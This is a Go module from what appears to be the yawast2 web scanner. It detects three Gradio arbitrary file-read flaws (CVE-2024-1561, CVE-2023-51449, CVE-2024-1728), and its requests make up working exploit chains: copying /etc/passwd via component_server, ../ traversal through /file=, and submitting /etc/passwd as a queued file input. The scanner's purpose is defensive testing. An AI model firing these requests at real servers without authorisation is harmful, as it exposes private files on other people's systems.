package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"mime/multipart"
	"net/http"
	"net/url"
	"path"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(GradioFiles{}) }

const (
	ruleGradioComponent = "app.gradio.cve-2024-1561"
	ruleGradioUpload    = "app.gradio.cve-2023-51449"
	ruleGradioFileData  = "app.gradio.cve-2024-1728"
)

// GradioFiles checks Gradio apps for two ways to read any file, without
// credentials:
//
//   - CVE-2024-1561 (before 4.13.0): /component_server calls any method of
//     a component, move_resource_to_block_cache among them, which copies
//     any file into Gradio's cache, where /file= serves it. The probe
//     copies /etc/passwd and reads the copy.
//   - CVE-2023-51449 (4.0 to 4.10): /file= doesn't keep paths inside an
//     upload's directory. The probe uploads a small file holding a random
//     marker (Gradio keeps it in its temporary cache) and reads
//     /etc/passwd through ../ from its directory.
//   - CVE-2024-1728 (before 4.19.2): an event whose input is a file
//     component (File, Files, UploadButton) takes any path of the server's
//     as the "upload" and copies that file into the cache. The probe sends
//     /etc/passwd as the input of the app's first such event, through the
//     queue, and reads the copy its output names (the app's function runs
//     once with it).
//
// It reads /config (Gradio, its version, and its components); each probe
// runs only where the version doesn't rule it out. A passwd line is the
// finding. Both write only into Gradio's temporary cache. Validated on
// 4.10.0, 4.12.0, and 4.13.0 in test/labs/gradio.
type GradioFiles struct{}

func (GradioFiles) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.gradio-files",
		Name: "Gradio arbitrary file read (CVE-2024-1561, CVE-2023-51449)",
		Description: "On Gradio (its /config), has component_server copy /etc/passwd into the cache and reads it " +
			"(CVE-2024-1561), and uploads a small marker file and reads /etc/passwd through ../ from its directory " +
			"(CVE-2023-51449), and sends /etc/passwd as a file input of the app's (CVE-2024-1728). Writes only into Gradio's " +
			"temporary cache.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "gradio", "python", "ai", "traversal", "disclosure"},
		Rules:         []string{ruleGradioComponent, ruleGradioUpload, ruleGradioFileData},
	}
}

// gradioBefore is whether version v is known and before fixed (unknown
// versions are tried).
func gradioBefore(v, fixed string) bool {
	pv, ok := versions.ParseVersion(v)
	if !ok {
		return true
	}
	f, _ := versions.ParseVersion(fixed)
	return versions.Compare(pv, f) < 0
}

func (GradioFiles) Run(ctx context.Context, env *engine.Env) error {
	cx, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/config"}).String())
	if err != nil || cx.Response.StatusCode != http.StatusOK {
		return nil
	}
	var cfg struct {
		Version    string `json:"version"`
		Components []struct {
			ID   int    `json:"id"`
			Type string `json:"type"`
		} `json:"components"`
		Dependencies []gradioDep `json:"dependencies"`
	}
	if json.Unmarshal(cx.Body, &cfg) != nil || cfg.Version == "" || len(cfg.Components) == 0 {
		return nil // not Gradio
	}
	read := func(file string) ([]byte, string, bool) {
		u := env.Target.ResolveReference(&url.URL{Path: "/"}).String() + "file=" + file
		req, err := rawRequest(ctx, env, http.MethodGet, "/file="+file, "")
		if err != nil {
			return nil, "", false
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil, "", false
		}
		m := passwdLine.Find(ex.Body)
		return m, u, m != nil
	}
	if gradioBefore(cfg.Version, "4.13.0") {
		for i, c := range cfg.Components {
			if i >= 3 || ctx.Err() != nil {
				break
			}
			body, _ := json.Marshal(map[string]any{"component_id": fmt.Sprint(c.ID), "data": "/etc/passwd",
				"fn_name": "move_resource_to_block_cache", "session_hash": "yawast"})
			cs := env.Target.ResolveReference(&url.URL{Path: "/component_server"}).String()
			req, err := http.NewRequestWithContext(ctx, http.MethodPost, cs, bytes.NewReader(body))
			if err != nil {
				return nil
			}
			req.Header.Set("Content-Type", "application/json")
			ex, err := env.HTTP.Do(req)
			if err != nil || ex.Response.StatusCode != http.StatusOK {
				continue
			}
			var copied string
			if json.Unmarshal(ex.Body, &copied) != nil || !strings.HasPrefix(copied, "/") {
				continue
			}
			if m, u, ok := read(copied); ok {
				ev := ex.Evidence()
				ev.Payload = string(body)
				ev.Highlight = string(m)
				ev.Data = map[string]string{"version": cfg.Version, "copy": copied, "read": u,
					"shown": "component_server copied /etc/passwd into the cache, and /file= served the copy"}
				env.Emit(finding.Finding{RuleID: ruleGradioComponent, Confidence: finding.ConfidenceCertain,
					Location: finding.Location{URL: cs, Method: http.MethodPost, Parameter: "fn_name", ParameterIn: "body"},
					Evidence: ev})
				break
			}
		}
	}
	if gradioBefore(cfg.Version, "4.19.2") {
		files := map[int]bool{}
		for _, c := range cfg.Components {
			if c.Type == "file" || c.Type == "files" || c.Type == "uploadbutton" {
				files[c.ID] = true
			}
		}
		gradioFileData(ctx, env, cfg.Version, cfg.Dependencies, files, read)
	}
	if gradioBefore(cfg.Version, "4.11.0") {
		mk := make([]byte, 6)
		_, _ = rand.Read(mk)
		marker := "yawast" + hex.EncodeToString(mk)
		var body bytes.Buffer
		w := multipart.NewWriter(&body)
		part, _ := w.CreateFormFile("files", marker+".txt")
		_, _ = part.Write([]byte(marker + "\n"))
		_ = w.Close()
		up := env.Target.ResolveReference(&url.URL{Path: "/upload"}).String()
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, up, &body)
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", w.FormDataContentType())
		ex, err := env.HTTP.Do(req)
		var paths []string
		if err != nil || json.Unmarshal(ex.Body, &paths) != nil || len(paths) == 0 || !strings.HasPrefix(paths[0], "/") {
			return nil
		}
		climb := path.Dir(paths[0]) + "/" + strings.Repeat("../", 10) + "etc/passwd"
		if m, u, ok := read(climb); ok {
			ev := ex.Evidence()
			ev.Payload = climb
			ev.Highlight = string(m)
			ev.Data = map[string]string{"version": cfg.Version, "upload": paths[0], "read": u,
				"shown": "/file= served /etc/passwd through ../ from an upload's directory"}
			env.Emit(finding.Finding{RuleID: ruleGradioUpload, Confidence: finding.ConfidenceCertain,
				Location: finding.Location{URL: u, Method: http.MethodGet, Parameter: "file", ParameterIn: "path"},
				Evidence: ev})
		}
	}
	return nil
}

// gradioDep is an event of the app's, as /config lists it.
type gradioDep struct {
	Targets [][]any `json:"targets"`
	Inputs  []int   `json:"inputs"`
	Backend bool    `json:"backend_fn"`
}

// gradioFileData sends /etc/passwd as the file input of the first event
// that takes one (CVE-2024-1728) and reads the copy its output names.
func gradioFileData(ctx context.Context, env *engine.Env, version string, deps []gradioDep, files map[int]bool,
	read func(string) ([]byte, string, bool)) {
	for i, d := range deps {
		if !d.Backend || len(d.Targets) == 0 || len(d.Targets[0]) == 0 {
			continue
		}
		data := make([]any, len(d.Inputs))
		found := false
		for j, in := range d.Inputs {
			if files[in] && !found {
				data[j] = map[string]any{"path": "/etc/passwd", "orig_name": "passwd", "meta": map[string]string{"_type": "gradio.FileData"}}
				found = true
			}
		}
		if !found {
			continue
		}
		trigger, _ := d.Targets[0][0].(float64)
		mk := make([]byte, 6)
		_, _ = rand.Read(mk)
		session := "yawast" + hex.EncodeToString(mk)
		body, _ := json.Marshal(map[string]any{"data": data, "event_data": nil, "fn_index": i, "trigger_id": int(trigger),
			"session_hash": session})
		join := env.Target.ResolveReference(&url.URL{Path: "/queue/join"}).String()
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, join, bytes.NewReader(body))
		if err != nil {
			return
		}
		req.Header.Set("Content-Type", "application/json")
		if ex, err := env.HTTP.Do(req); err != nil || ex.Response.StatusCode != http.StatusOK {
			return
		}
		stream, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/queue/data", RawQuery: "session_hash=" + session}).String())
		if err != nil {
			return
		}
		for _, p := range gradioOutputPaths(stream.Body) {
			if m, u, ok := read(p); ok {
				ev := stream.Evidence()
				ev.Payload = string(body)
				ev.Highlight = string(m)
				ev.Data = map[string]string{"version": version, "copy": p, "read": u,
					"shown": "the app took /etc/passwd as an upload, copied it into the cache, and /file= served the copy"}
				env.Emit(finding.Finding{RuleID: ruleGradioFileData, Confidence: finding.ConfidenceCertain,
					Location: finding.Location{URL: join, Method: http.MethodPost, Parameter: "data", ParameterIn: "body"},
					Evidence: ev})
				return
			}
		}
		return // one event is enough
	}
}

// gradioOutputPaths are the file paths in the outputs of a queue's event
// stream (data: lines, process_completed).
func gradioOutputPaths(body []byte) []string {
	var out []string
	for _, line := range strings.Split(string(body), "\n") {
		line = strings.TrimSpace(line)
		if !strings.HasPrefix(line, "data:") {
			continue
		}
		var msg struct {
			Msg    string `json:"msg"`
			Output struct {
				Data []json.RawMessage `json:"data"`
			} `json:"output"`
		}
		if json.Unmarshal([]byte(strings.TrimSpace(strings.TrimPrefix(line, "data:"))), &msg) != nil || msg.Msg != "process_completed" {
			continue
		}
		for _, d := range msg.Output.Data {
			var f struct {
				Path string `json:"path"`
			}
			if json.Unmarshal(d, &f) == nil && strings.HasPrefix(f.Path, "/") {
				out = append(out, f.Path)
			}
		}
	}
	return out
}
